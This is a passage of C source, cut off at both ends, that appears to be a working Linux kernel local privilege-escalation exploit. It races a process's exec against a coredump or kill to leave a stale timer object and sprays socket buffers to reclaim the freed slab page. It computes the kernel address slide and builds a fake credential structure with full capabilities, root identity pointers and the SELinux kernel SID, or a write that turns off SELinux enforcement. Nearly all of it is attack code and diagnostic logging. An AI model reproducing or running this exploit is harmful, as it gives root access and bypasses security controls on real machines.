        unsigned long long ttg = atomic_load(&g_stage_page->t_tid_gone);
        long long rtg = ttg ? ((t1 ? (long long)(ttg - t1) : (long long)ttg) /
                               1000) : -1;
        long long rkg = (ttg && tk) ? (long long)(tk - ttg) / 1000 : -1;

        hb[0] = 0;
        for (int i = 0; i < LOCKERS && off < (int)sizeof(hb); i++)
        {
            unsigned long long hi = atomic_load(&g_stage_page->hold[i].in);
            unsigned long long ho = atomic_load(&g_stage_page->hold[i].out);
            unsigned hn = atomic_load(&g_stage_page->hold[i].n);
            long long rin = hi ? ((t1 ? (long long)(hi - t1) : (long long)hi) /
                                  1000) : -1;
            long long rout = ho ? ((t1 ? (long long)(ho - t1) : (long long)ho) /
                                   1000) : -1;
            int held = 0;
            long long gap = -1;

            if (hi && tk)
            {
                held = (hi <= tk) && (ho < hi || ho >= tk);
                if (!held && ho && ho <= tk)
                    gap = (long long)(tk - ho) / 1000;
            }
            off += snprintf(hb + off, sizeof(hb) - (size_t)off,
                            "%sL%d=%lld/%lld/%u held=%d gap=%lld",
                            i ? " " : "", i, rin, rout, hn, held, gap);
        }
        logf("[holds] plant%d %s tid_gone=%lld kg=%lld %s\n", tag, when, rtg,
             rkg, hb);
    }
    if (!strcmp(when, "zombie"))
        log_obs_hist(tag, when);
}

/* The observer histogram (TIMER_OBS_HIST): the parent's own state timeline for
 * the tgid, split at the pid exchange, plus the wchan of the first 'D' in each
 * phase.  Printed once per plant (at the zombie stage), after the observer is
 * joined.  Times are microseconds relative to the gate-in stamp (t1), like the
 * [stage] line. */
static long long obs_rel_us(unsigned long long t, unsigned long long t1)
{
    if (!t)
        return -1;
    return t1 ? (long long)(t - t1) / 1000 : (long long)(t / 1000);
}

static void log_obs_hist(int tag, const char *when)
{
    struct plant_stage *pg = g_stage_page;
    unsigned long long t1, tfirst, tlast, gap, fd[2], ld[2];
    unsigned cnt[2][6], n, ntr, ovf;
    unsigned long long cp[2][2];
    long long cpu_d[2];
    char tr[512];
    int off = 0, ok[2];

    if (!pg || !atomic_load(&pg->obs_hist))
        return;
    t1 = atomic_load(&pg->t[1]);
    n = atomic_load(&pg->obs_n);
    gap = atomic_load(&pg->obs_max_gap);
    tfirst = atomic_load(&pg->obs_t_first);
    tlast = atomic_load(&pg->obs_t_last);
    ntr = atomic_load(&pg->obs_ntr);
    ovf = atomic_load(&pg->obs_tr_overflow);
    for (int p = 0; p < 2; p++)
    {
        for (int b = 0; b < 6; b++)
            cnt[p][b] = atomic_load(&pg->obs_cnt[p][b]);
        fd[p] = atomic_load(&pg->obs_first_d[p]);
        ld[p] = atomic_load(&pg->obs_last_d[p]);
        ok[p] = atomic_load(&pg->obs_wchan_ok[p]);
        cp[p][0] = atomic_load(&pg->obs_cpu[p][0]);
        cp[p][1] = atomic_load(&pg->obs_cpu[p][1]);
        cpu_d[p] = (cnt[p][0] + cnt[p][1] + cnt[p][2] + cnt[p][3] +
                    cnt[p][4] + cnt[p][5])
                       ? (long long)(cp[p][1] - cp[p][0])
                       : -1;
    }
    {
        static const char lg[6] = {'R', 'S', 'D', 'Z', '0', '?'};

        tr[0] = 0;
        for (unsigned i = 0; i < ntr && off < (int)sizeof(tr) - 16; i++)
            off += snprintf(tr + off, sizeof(tr) - (size_t)off, "%s%c@%lld",
                            i ? "," : "", lg[pg->obs_tr[i].c & 7],
                            obs_rel_us(pg->obs_tr[i].t, t1));
        if (ovf)
            snprintf(tr + off, sizeof(tr) - (size_t)off, "%s..",
                     ntr ? "," : "");
        if (!tr[0])
            snprintf(tr, sizeof tr, "-");
    }
    logf("[obs] plant%d %s n=%u gap=%lluus first=%lld last=%lld "
         "pre R/S/D/Z/0/x=%u/%u/%u/%u/%u/%u "
         "post R/S/D/Z/0/x=%u/%u/%u/%u/%u/%u "
         "firstD=%lld lastD=%lld postD=%lld post2D=%lld "
         "cpu=%lld/%lld tr=%s wpre=%s wpost=%s wpost2=%s\n",
         tag, when, n, gap / 1000, obs_rel_us(tfirst, t1),
         obs_rel_us(tlast, t1), cnt[0][0], cnt[0][1], cnt[0][2], cnt[0][3],
         cnt[0][4], cnt[0][5], cnt[1][0], cnt[1][1], cnt[1][2], cnt[1][3],
         cnt[1][4], cnt[1][5], obs_rel_us(fd[0], t1), obs_rel_us(ld[0], t1),
         obs_rel_us(fd[1], t1),
         obs_rel_us(atomic_load(&pg->obs_post2_d), t1), cpu_d[0], cpu_d[1], tr,
         ok[0] ? pg->obs_wchan[0] : "-", ok[1] ? pg->obs_wchan[1] : "-",
         atomic_load(&pg->obs_post2_wchan_ok) ? pg->obs_post2_wchan : "-");
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    pthread_t obs_th;
    struct leader_obs obs;
    int obs_started = 0;
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2], arm_p[2];
    long t_arm = -1, t_go = 0;
    memset(res, 0, sizeof(*res));
    /* The explicit verdict defaults: a plant that returns without a class
     * is terminal; the success/retry paths overwrite it (timer/arm_mode.h). */
    res->outcome = TIMER_PLANT_TERMINAL;
    res->d_phase = TIMER_D_PHASE_NONE;
    res->kill_reason = TIMER_KILL_NONE;
    memset(&g_tax, 0, sizeof(g_tax)); /* V3B: per-attempt classification */
    plant_env_init();
    /* Captured after plant_env_init(): the first plant's TIMER_ARM/marker
     * parse happens there, so an env-selected arm must be reflected here. */
    res->arm = g_arm_mode;
    if (plan_plant_cpus() < 0)
    {
        logf("[-] plant%d: layout lost\n", tag);
        return;
    }
    logf("[+] vma range: %lu VMAs (%lu MB)\n", g_vma_count,
         (g_vma_count * PAGE) >> 20);
    logf("[+] spray schedule: %s (pre=%d post=%d) main_on_victim=%d gate=%d idle=%d leader_away=%d kill_dump=%d\n",
         g_spray_early ? "early-continuous" : "after-zombie+free-event",
         g_spray_pre, g_spray_post, g_log_on_victim, g_gate_env, g_spray_idle,
         g_leader_away, g_kill_dump);
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go) ||
        pipe(arm_p))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    if (!g_stage_page)
    {
        void *sp = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                        MAP_SHARED | MAP_ANONYMOUS, -1, 0);

        if (sp != MAP_FAILED)
            g_stage_page = sp;
    }
    if (g_stage_page)
    {
        memset(g_stage_page, 0, PAGE);
        /* The per-plant generation (never 0, never reused): helpers of an
         * older plant see the mismatch and leave this page alone. */
        atomic_store(&g_stage_page->gen, ++g_plant_gen);
    }
    /* The ordered release needs the gate and one shared page (the gate's
     * second-hold handshake and the parent's observations).  Without either,
     * the old single-hold shape stays available as the diagnostic control. */
    g_order = g_gate_env && g_stage_page != NULL && g_order_env;
    logf("[+] ordered release: %s (B=%lluus exit_files=%d)\n",
         g_order ? "on (two holds)" : "off (single hold / no gate)",
         g_order_wait_b_ns / 1000ull, g_exit_files);
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        close(arm_p[0]);
        child_restore_signals();
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        /* Only the early schedule uses the arm signal; without a reader on
         * the other end the write would get EPIPE. */
        if (g_spray_early)
            g_arm_w = arm_p[1];
        else
            close(arm_p[1]);
        run_target();
        _exit(115);
    }
    (void)setpgid(T, T);
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    close(arm_p[1]);
    g_timer_go_w = timer_go[1];
    /* In the early schedule the parent waits for the exec thread's arm; the
     * legacy schedule has no reader, so the read end is closed here. */
    if (g_spray_early)
        g_arm_r = arm_p[0];
    else
        close(arm_p[0]);
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        plant_kill_group(T);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    struct plant_ids ids = {0, 0, 0, -1, -1, 0};
    int etid = 0;
    if (read(tid_p[0], &ids, sizeof(ids)) != sizeof(ids))
        logf("[-] exec tid not received\n");
    etid = ids.tid;
    if (ids.cpu < 0)
    {
        plant_kill_group(T);
        waitpid(T, NULL, 0);
        layout_fail("[-] layout: plant%d exec did not report its cpu\n", tag);
    }
    if (ids.cpu != g_cpus.victim)
    {
        plant_kill_group(T);
        waitpid(T, NULL, 0);
        layout_fail("[-] layout: plant%d exec landed cpu%d, victim cpu%d\n",
                    tag, ids.cpu, g_cpus.victim);
    }
    if (TRIGGER == TRIGGER_CORE_STATE && ids.crasher_cpu >= 0)
    {
        if (g_gate_env && ids.crasher_cpu == g_cpus.victim)
        {
            plant_kill_group(T);
            waitpid(T, NULL, 0);
            layout_fail("[-] layout: plant%d crasher on the victim under "
                        "the gate\n", tag);
        }
        if (!g_gate_env && ids.crasher_cpu != g_cpus.victim)
        {
            plant_kill_group(T);
            waitpid(T, NULL, 0);
            layout_fail("[-] layout: plant%d crasher landed cpu%d, victim "
                        "cpu%d\n", tag, ids.crasher_cpu, g_cpus.victim);
        }
    }
    /* The exec thread passes the helper pids over the tid pipe; the sentinel
     * is the only mm user whose SIGKILL is set by the coredump's zap (and by
     * nothing else), so its pending bit marks the zap.  Poll it and kill the
     * dumper; the dump's page-cache writes are the post-free splitter. */
    if (g_kill_dump && TRIGGER == TRIGGER_CORE_STATE)
    {
        static struct kill_args ka;
        pthread_t kth;

        g_dump_kill_seen = -1;
        g_dump_kill_pid = 0;
        ka.target = (int)T;
        ka.crasher = ids.crasher;
        ka.sentinel = ids.sentinel;
        if (!pthread_create(&kth, NULL, kill_dump_thread, &ka))
            pthread_detach(kth);
        else
            logf("[!] dump kill: thread spawn failed\n");
    }

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(ids.cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        plant_kill_group(T);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            plant_kill_group(T);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        plant_kill_group(T);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    /*
     * The victim slab must be ours end to end: a single foreign k_itimer in
     * the same 8 KiB page keeps it off the buddy list forever, so the burst
     * can never see it (free_seen=0).  Draw again instead of racing a page
     * that cannot free.
     */
    /* A slab not fully ours is not a reason to abort -- it is one of the
     * reasons the page cannot reach the buddy, and the taxonomy records it. */
    if (slab_own < (int)(0x2000 / TIMER_ALLOC))
        logf("[tax] victim slab not fully ours (%d/%d); continuing\n",
             slab_own, (int)(0x2000 / TIMER_ALLOC));
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    g_slide = site0 - STATIC_TIMER_SITE;
    /* Consistency assertion: the site passed the adjusted low21 filter, so the
     * full slide's low 21 bits must equal the calibrated one. */
    if ((g_slide & TIMER_MATCH_MASK) != g_slide_low21)
    {
        trace_stop();
        plant_kill_group(T);
        waitpid(T, NULL, 0);
        logf("[-] plant%d slide mismatch site=%#llx slide=%#llx low21=%#llx "
             "want=%#llx\n", tag, site0, g_slide, g_slide & TIMER_MATCH_MASK,
             g_slide_low21);
        return;
    }

    {
        size_t off = (size_t)((V & 0x1fff) + g_timer_node_off);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            plant_kill_group(T);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            size_t cred_end = 0x10; /* usage + uid/gid */
            /* The fake security blob must cover the SELinux struct at its
             * runtime LSM offset (security_blob) and its sid field. */
            size_t blob_need = (size_t)g_cred.security_blob +
                               g_cred.sid_offset + 4;
            int fit = 0;

            if (blob_need < 8)
                blob_need = 8;

#define CRED_END(offset, size)                                                \
    do                                                                        \
    {                                                                         \
        if ((size_t)(offset) + (size) > cred_end)                             \
            cred_end = (size_t)(offset) + (size);                             \
    } while (0)
            CRED_END(g_cred.caps_offset, (size_t)g_cred.caps_count * 8);
            CRED_END(g_cred.security_offset, 8);
            CRED_END(g_cred.user_offset, 8);
            CRED_END(g_cred.group_info_offset, 8);
            if (g_cred.user_ns_offset)
                CRED_END(g_cred.user_ns_offset, 8);
            if (g_cred.ucounts_offset)
                CRED_END(g_cred.ucounts_offset, 8);
            if (cred_end > CRED_REQ)
                cred_end = CRED_REQ;
#undef CRED_END
            if (off + cred_end > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                plant_kill_group(T);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                res->outcome = TIMER_PLANT_RETRY_OTHER;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + blob_need > 0x2000)
                    continue;
                if (b + blob_need <= off || off + cred_end <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                plant_kill_group(T);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                res->outcome = TIMER_PLANT_RETRY_OTHER;
                return;
            }
            build_payload(payload, off, V + g_timer_node_off, target);
            /*
             * The payload starts zeroed, so usage, uid..fsgid and securebits
             * are 0; rb_erase dirties uid/gid with the node address and the
             * later zero plants repair them.  The overlay supplies the caps,
             * the four identity pointers and the SELinux SID.
             */
            for (unsigned i = 0; i < g_cred.caps_count; i++)
                *(unsigned long long *)(payload + off + g_cred.caps_offset +
                                        i * 8) = FULLCAP;
            *(unsigned long long *)(payload + off + g_cred.security_offset) =
                page + blob;
            *(unsigned long long *)(payload + off + g_cred.user_offset) =
                ROOT_USER_STATIC + g_slide;
            if (g_cred.user_ns_offset)
                *(unsigned long long *)(payload + off +
                                        g_cred.user_ns_offset) =
                    INIT_USER_NS_STATIC + g_slide;
            if (g_cred.ucounts_offset)
                *(unsigned long long *)(payload + off +
                                        g_cred.ucounts_offset) =
                    INIT_UCOUNTS_STATIC + g_slide;
            *(unsigned long long *)(payload + off + g_cred.group_info_offset) =
                INIT_GROUPS_STATIC + g_slide;
            /* The composite LSM cred blob is assigned in CONFIG_LSM order:
             * cred->security + security_blob is the SELinux cred blob. Bytes
             * before it belong to another LSM (Landlock's domain pointer at
             * offset 0) and stay zero: a NULL domain is a valid task with no
             * Landlock ruleset. */
            *(unsigned int *)(payload + blob + g_cred.security_blob) =
                SELINUX_SID_KERNEL; /* osid */
            *(unsigned int *)(payload + blob + g_cred.security_blob +
                              g_cred.sid_offset) = SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else if (mode == 3)
        {
            /* Pointer-valued SELinux write: the stored word must zero the
             * enforcing byte (byte 0 = 0), keep the initialized byte's bit 0
             * set, and give the erase a mapped parent whose child slot can
             * take the collateral.
             *
             * The timer's erase is rb_erase_cached inside cleanup_timerqueue:
             * because the stale node IS the queue's rb_leftmost, rb_next(node)
             * runs BEFORE the erase and walks the node's parent chain through
             * our pc value. A bare external pointer (e.g. the anchor scratch)
             * makes rb_next return that pointer as the queue's next node and
             * the loop then erases garbage (measured: instant reset). The
             * value must therefore live in OUR page, shaped so rb_next(node)
             * returns NULL: node->rb_right=0, rb_parent(node)=P, P->rb_right
             * = node, P->__rb_parent_color=0 => rb_next climbs node -> P and
             * stops at parent 0. After the erase the collateral writes target
             * into P->rb_right (P+8), inside our page. */
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long node = V + g_timer_node_off;
            unsigned long long P = 0;
            size_t px = 0;

            if (off + 0x18 > SOCKBUF || g_selinux_initialized_off >= 8)
            {
                logf("[!] plant%d selinux ptr: node off=%#zx spills\n",
                     tag, off);
                plant_kill_group(T);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                res->outcome = TIMER_PLANT_RETRY_OTHER;
                return;
            }
            {
                size_t x, shift = 8u * g_selinux_initialized_off;

                for (x = 0x100; x + 0x18 <= 0x2000; x += 0x100)
                {
                    unsigned long long p = page + x;

                    if ((p & 0xffULL) != 0)
                        continue;
                    if (((p >> shift) & 1ULL) == 0)
                        continue;
                    /* Keep the erase's read/write away from the node payload. */
                    if (!(p + 0x18 <= node || node + 0x18 <= p))
                        continue;
                    P = p;
                    px = x;
                    break;
                }
            }
            if (!P)
            {
                logf("[!] plant%d selinux ptr: page %#llx leaves "
                     "initialized (byte %u) even; retry\n",
                     tag, page, g_selinux_initialized_off);
                plant_kill_group(T);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                res->outcome = TIMER_PLANT_RETRY_OTHER;
                return;
            }
            build_payload(payload, off, P, target);
            /* The fake "next" node at P: rb_next(node) must terminate at 0. */
            *(unsigned long long *)(payload + px + 0x00) = 0;
            *(unsigned long long *)(payload + px + 0x08) = node;
            *(unsigned long long *)(payload + px + 0x10) = 0;
            logf("[+] plant%d selinux ptr value=%#llx page=%#llx px=%#zx\n",
                 tag, P, page, px);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/%d base=%#llx\n",
             tag, V, V + g_timer_node_off, pfn, slab_pfn, g_slide, nrec,
             slab_own, (int)(0x2000 / TIMER_ALLOC), g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;
        int ncpu = 0, cpus[TRACE_CPUS];

        if (g_spray_early)
        {
            /*
             * The early spray runs while the trigger race is being decided,
             * so it must not take CPU time from any participant: the victim
             * CPU (exec thread, crasher), the lockers' CPUs (their mprotect
             * cadence is what makes the coredump's write lock queue first)
             * or the logger (the parent's arm/zombie/scan latency).  The
             * freed page is in the zone's shared buddy lists, so any other
             * CPU's order-1 request can take it.
             */
            for (int i = 0; i < g_n_avail; i++)
            {
                int c = g_avail[i], used = 0;

                if (c == g_cpus.victim || c == g_cpus.log)
                    used = 1;
                for (int k = 0; k < g_cpus.n_locker; k++)
                    if (c == g_cpus.locker[k])
                        used = 1;
                if (!used)
                    cpus[ncpu++] = c;
            }
            if (!ncpu)
                for (int i = 0; i < g_n_avail; i++)
                    if (g_avail[i] != g_cpus.victim)
                        cpus[ncpu++] = g_avail[i];
            if (!ncpu)
                cpus[ncpu++] = g_cpus.victim;
            logf("[+] early spray cpus");
            for (int i = 0; i < ncpu; i++)
                logf(" %d", cpus[i]);
            logf("\n");
        }
        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = g_spray_early ? cpus[i % ncpu]
                                        : g_cpus.spray[i % g_cpus.n_spray];
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Start the two process-table observations before the release: 'D' arms
     * the gate's second hold, the comm change records the pid exchange.
     * Failure to start is not fatal; the gate fails closed without the arm.
     */
    if (g_order)
    {
        obs.target = (int)T;
        obs.crasher = ids.crasher;
        obs.locker0 = ids.locker0;
        obs.landed = -1;
        {
            const char *e = getenv("TIMER_OBS_HIST");

            obs.hist = e && atoi(e) != 0;
            e = getenv("TIMER_OBS_SPIN");
            obs.spin = e && atoi(e) != 0;
        }
        atomic_store(&g_obs_stop, 0);
        if (!pthread_create(&obs_th, NULL, leader_observer, &obs))
            obs_started = 1;
        else
            logf("[!] plant%d leader observer failed; the gate will stay at "
                 "one hold\n", tag);
        /* The exit-work lever must be in place before the release.  On
         * killable it widens exit_mm's read release -> the leader's exit, so
         * the second hold's grant happens before the exec's read (a queued
         * writer alone does not block the read's fast path; a *granted* one
         * does). */
        {
            unsigned long long t0 = now_ns();

            while (!atomic_load(&g_stage_page->prep_done))
            {
                if (now_ns() - t0 > 2000000000ull)
                {
                    logf("[!] plant%d exit lever prep timeout\n", tag);
                    break;
                }
                usleep(200);
            }
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    if (g_timer_go_w >= 0)
    {
        /* R3b.3: the timing instrument and the old tool's on-victim polling. */
        t_go = now_ms();
        if (g_log_on_victim)
            pin_role(g_cpus.victim, "main-plant");
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
    if (g_spray_early)
    {
        /* R3b.2: start the stream on the arm signal (written by the exec
         * thread just before execve), so the whole budget covers the free
         * window instead of the lockers' and the spin's run-up. */
        if (g_arm_r >= 0)
        {
            struct pollfd pf = {.fd = g_arm_r, .events = POLLIN};

            if (poll(&pf, 1, 5000) > 0)
            {
                char a;

                (void)read(g_arm_r, &a, 1);
                t_arm = now_ms();
            }
            else
                logf("[!] plant%d arm signal timeout; spraying anyway\n",
                     tag);
            close(g_arm_r);
            g_arm_r = -1;
        }
        atomic_store(&g_burst, 1);
    }

    siginfo_t si;
    unlink("core"); /* a stale dump from an earlier attempt */
    if (wait_zombie(T, &si))
    {
        if (obs_started)
        {
            atomic_store(&g_obs_stop, 1);
            pthread_join(obs_th, NULL);
            log_observer_cpu(&obs);
        }
        atomic_store(&g_burst, 1); /* TAXONOMY BUILD: unblock the sprayers */
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        if (g_log_on_victim)
            pin_role(g_cpus.log, "main");
        g_held++;
        return;
    }
    if (obs_started)
    {
        atomic_store(&g_obs_stop, 1);
        pthread_join(obs_th, NULL);
        log_observer_cpu(&obs);
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    log_plant_stage(tag, "zombie");
    if (t_arm >= 0)
        logf("[+] plant%d arm->zombie %ld ms\n", tag, now_ms() - t_arm);
    if (g_dump_kill_seen >= 0)
        logf("[+] dump kill: %s -> crasher=%d\n",
             g_dump_kill_seen ? "zap seen; SIGKILL" : "zap not seen",
             g_dump_kill_pid);
    if (t_go > 0)
        logf("[+] plant%d go->zombie %ld ms\n", tag, now_ms() - t_go);
    if (g_log_on_victim)
        pin_role(g_cpus.log, "main");
    /*
     * The timing verifier, early at the zombie point (timer-timing-
     * verifier-plan.md §3.3).  On the killable trigger two fail-closed
     * classes are decided here:
     *   - hold-short (kill >= h2e): the second hold returned before the
     *     killer's SIGKILL, so the exec read was granted and the successful
     *     exec already dequeued the timers; only this class is retunable;
     *   - hold-unreturned (kill && !h2e): the target is already a zombie
     *     while the second hold has not returned.  The hold was not granted
     *     over the target's exit (the gate helper is a separate CLONE_VM
     *     process that may stamp h2e only later), so the late reap-time h2e
     *     must not be used to accept the plant; fail closed and do not
     *     retune (no measured hold).
     * Both fail closed before the burst: no spray, no waitpid, zombie held
     * like a burst miss, so cleanup_timerqueue() is never entered.
     */
    if (TRIGGER == TRIGGER_KILLABLE && si.si_code == CLD_KILLED)
    {
        struct timer_timing t = plant_timing();

        if (t.hold_short || t.hold_unreturned)
        {
            atomic_store(&g_burst, 1);
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            for (int i = 0; i < SPRAY_THREADS; i++)
                pthread_join(th[i], NULL);
            trace_stop();
            if (t.hold_unreturned)
                log_timing_unreturned(tag, &t);
            else
                log_timing_miss(tag, &t);
            res->timing_miss = 1;
            res->timing = t;
            res->reaped = 0;
            res->retry = 1;
            res->outcome = TIMER_PLANT_EXEC_SUCCEEDED_KILLED;
            res->arm = g_arm_mode;
            if (g_stage_page)
            {
                res->d_phase = atomic_load(&g_stage_page->d_phase);
                res->kill_reason = atomic_load(&g_stage_page->kill_reason);
            }
            g_held++;
            free(payload);
            logf("[-] plant%d timing %s; holding zombie%s\n", tag,
                 t.hold_unreturned ? "hold-unreturned" : "hold-short",
                 t.hold_unreturned ? ", not retunable" : ", retryable");
            return;
        }
    }
    /*
     * The killable trigger dies by the killer's SIGKILL; the core_state
     * trigger dies by the coredump's zap of the shared mm (the crash signal),
     * which waitid reports as CLD_DUMPED.
     */
    if (si.si_code != CLD_KILLED &&
        !(TRIGGER == TRIGGER_CORE_STATE && si.si_code == CLD_DUMPED &&
          si.si_status == SIGSEGV))
    {
        atomic_store(&g_burst, 1); /* TAXONOMY BUILD: unblock the sprayers */
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry.  The
             * crash was never released (the gate failed closed, or the crash
             * lost the line); classify from the records first (the killer may
             * still be finishing its arm wait in the same process group that
             * the teardown below kills), then tear down the whole plant group
             * (T plus its CLONE_VM helpers) so no helper lingers on the
             * shared page. */
            res->arm = g_arm_mode;
            if (g_stage_page)
            {
                res->d_phase = atomic_load(&g_stage_page->d_phase);
                if (TRIGGER == TRIGGER_CORE_STATE)
                {
                    /* Core_state verdict from the records: the arm stamp
                     * (second_hold) and the crash release (t_crash_flag). */
                    res->kill_reason =
                        atomic_load(&g_stage_page->kill_reason);
                    res->outcome = timer_core_state_outcome(
                        atomic_load(&g_stage_page->arm_stamped),
                        atomic_load(&g_stage_page->t_crash_flag) != 0);
                }
                else
                {
                    /* The killer is a helper that may still be in its own
                     * arm wait when the victim is reaped; wait briefly for
                     * its recorded reason before classifying (the arm wait
                     * is bounded at ARM_WAIT_MS and the killer stores the
                     * reason before it exits, so the failed-plant cost stays
                     * small). */
                    unsigned long long kr_deadline =
                        now_ns() + 120000000ull;

                    while (!atomic_load(&g_stage_page->kill_reason) &&
                           now_ns() < kr_deadline)
                        usleep(1000);
                    res->kill_reason =
                        atomic_load(&g_stage_page->kill_reason);
                    switch (res->kill_reason)
                    {
                    case TIMER_KILLED:
                        res->outcome = TIMER_PLANT_EXEC_SUCCEEDED_KILLED;
                        break;
                    case TIMER_KILL_NO_ARM:
                        res->outcome = TIMER_PLANT_ARM_NOT_STAMPED;
                        break;
                    case TIMER_KILL_T4_AFTER_H1:
                        res->outcome = TIMER_PLANT_T4_AFTER_H1;
                        break;
                    default:
                        res->outcome = TIMER_PLANT_KILLER_MISSING;
                        break;
                    }
                }
            }
            else
            {
                res->outcome = TIMER_PLANT_KILLER_MISSING;
            }
            plant_kill_group(T);
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page's free event is
     * seen, release phase 2 immediately: detecting the free before the
     * allocation would otherwise leave the page to the next caller.  This is
     * the product scheduling; the W2-D taxonomy build's fixed blind delay is
     * not used here (it exists to describe a tracefs-less variant).
     */
    long t1 = now_ms();
    int hit = 0;

    if (g_t_page_free)
        logf("[+] schedule: phase2 on the free event (id=%u)\n", g_t_page_free);
    else
        logf("[+] schedule: free event disabled; phase 1 only\n");
    {
        char tids[160];
        int off = 0;

        for (int i = 0; i < SPRAY_THREADS; i++)
            off += snprintf(tids + off, sizeof(tids) - (size_t)off, "%s%d",
